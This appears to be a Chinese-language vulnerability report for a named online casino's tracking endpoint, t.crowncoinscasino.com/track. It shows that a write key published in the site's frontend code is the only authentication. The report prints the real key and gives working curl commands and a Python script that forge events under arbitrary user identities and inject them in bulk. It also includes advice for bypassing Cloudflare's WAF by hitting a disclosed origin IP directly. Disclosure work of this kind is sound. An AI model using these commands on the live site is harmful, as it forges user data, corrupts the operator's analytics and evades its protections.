# t.crowncoinscasino.com POST /track 未授权事件写入与身份伪造（写键=前端公开 Mixpanel token）

## 目标与组件
- 入口：`https://t.crowncoinscasino.com/track`
- 服务端：GCP Cloud Run（直连源站 IP 34.170.215.93），Flask，服务名 client-events-reader（自建 Mixpanel 事件采集代理），前置 Cloudflare
- 机制：服务端唯一鉴权闸门是 HTTP 头 `x-write-key`，其合法值 = 前端 bundle 中公开的 Mixpanel project token

## 前置条件（零凭据、零账号）
1. 从主站公开 JS bundle 取写键：`https://crowncoinscasino.com` 的 `/js/_assets_client-*.js` 中
   `VITE_MIXPANEL_TOKEN="4ab1859904269538fa194535cdddfac7"`
   bundle 内 `Nz()` 以 `const _z="x-write-key"` 将该 token `setRequestHeader` 到 `t.` 域——即该 key 本就按设计公开，人人可得。
2. 无需注册账号、无会话、无 IP 白名单。

## 复现步骤

### 1) 单条伪造事件（证明公开 token 即写权限、distinct_id 可任意伪造）
```bash
curl -sk --noproxy '*' -X POST 'https://t.crowncoinscasino.com/track' \
  -H 'Content-Type: application/json' \
  -H 'x-write-key: 4ab1859904269538fa194535cdddfac7' \
  --data-binary '{"event":"probe","properties":{"token":"4ab1859904269538fa194535cdddfac7","distinct_id":"arbitrary-user-id","$insert_id":"poc-1"}}'
```
原始请求 / 判据：
```
POST /track HTTP/2
Host: t.crowncoinscasino.com
Content-Type: application/json
x-write-key: 4ab1859904269538fa194535cdddfac7

{"event":"probe","properties":{"token":"4ab1859904269538fa194535cdddfac7","distinct_id":"arbitrary-user-id","$insert_id":"poc-1"}}
```
→ `HTTP/2 200` `{"received":1}` = 受理成功；`distinct_id`/`user_id`/`time` 均可任意指定，身份伪造成立。

### 2) 证伪对照（证明 x-write-key 是唯一门禁）
- 不带 `x-write-key`（仅 properties.token）→ `401` `{"error":"unauthorized"}`
- 带错误写键 `x-write-key: WRONG-KEY` → `401` `{"error":"unauthorized"}`
→ 说明 200 案例确实通过了该 header 鉴权，服务端无 IP/UA/来源等其他校验。

### 3) 批量无上限（规模化污染生产分析数据）
同一请求 body 改为 JSON 数组（每条自带唯一 `$insert_id`）：
```bash
python3 - <<'EOF'
import json, urllib.request
KEY = "4ab1859904269538fa194535cdddfac7"
batch = [{"event":"bulk-probe","properties":{"token":KEY,"$insert_id":f"i{i}"}} for i in range(100)]
req = urllib.request.Request("https://t.crowncoinscasino.com/track",
    data=json.dumps(batch).encode(),
    headers={"Content-Type":"application/json","x-write-key":KEY})
print(urllib.request.urlopen(req).read().decode())
EOF
```
判据：`{"received":100}` = 无批量上限、无频率限制，可规模化写入。

## 失败时的常见原因
- `401 unauthorized`：`x-write-key` 缺失或错误；token 会随前端重新构建更换，需重新从最新 bundle 提取 `VITE_MIXPANEL_TOKEN`。
- bundle 文件名带构建 hash（如 `_assets_client-_ZpDTWti.js`），先抓主站 HTML 拿当前文件名再下载。
- 经 Cloudflare 被 WAF/风控拦截时：用 `--resolve t.crowncoinscasino.com:443:34.170.215.93` 直连 Cloud Run 源站（源站 IP 会漂移，需重新侦察确认）。
- `$insert_id` 建议每条唯一，否则下游 Mixpanel 可能按 insert_id 去重，批量效果打折。

## 影响与边界
- 可伪造任意 event / distinct_id / user_id / time，污染生产 Mixpanel 分析数据与用户行为画像。
- 无读回路可验证是否被下游奖励/风控逻辑消费，资金影响未证实 → 定级 low（2026-11-04）。
- 证据时间：2026-11-04 12:23–12:40 UTC，本机 macOS bash + curl，finding_id=148（task#30）。